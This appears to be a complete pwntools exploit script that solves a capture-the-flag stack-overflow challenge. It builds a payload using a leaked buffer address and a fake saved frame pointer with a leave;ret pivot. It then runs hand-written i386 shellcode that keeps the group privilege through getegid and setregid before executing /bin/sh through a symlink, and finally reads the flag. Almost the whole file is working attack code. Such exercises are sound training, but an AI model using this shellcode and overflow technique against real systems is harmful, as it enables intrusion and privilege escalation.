from pwn import *
import os

context.arch = 'i386'


# symbolic link to save bytes in the shellcode
if not os.path.exists('./z'):
    os.symlink('/bin/sh', './z')

io = process('./stack-ovfl-where-32', env={"PATH": ".:/usr/bin:/bin"})
io.recvuntil(b"Your buffer is at: ")
buffer_addr = int(io.recvline().strip(), 16)

leave_ret = 0x0804854c

shellcode = asm('''
    .att_syntax

    /* getegid() (50) */
    push $50
    pop %eax
    int $0x80
    
    /* setregid(eax, eax) (71) */
    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80
    
    /* execve("./z", 0, 0) (11) */
    push $11
    pop %eax
    cltd /* Clear %edx using the sign bit of %eax */
    push %edx
    push $0x7a /* 'z' */
    mov %esp, %ebx /* %ebx points to "z" */
    xor %ecx, %ecx
    int $0x80
''')


payload = b"AA" # offset
payload += p32(buffer_addr + 6) # fake ebp
payload += shellcode
payload = payload.ljust(38, b"B") # padding
payload += p32(buffer_addr - 2) # real ebp
payload += p32(leave_ret) # Overwrite real eip with leave ret

io.sendlineafter(b"Please type your name:", payload)
# io.interactive()

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
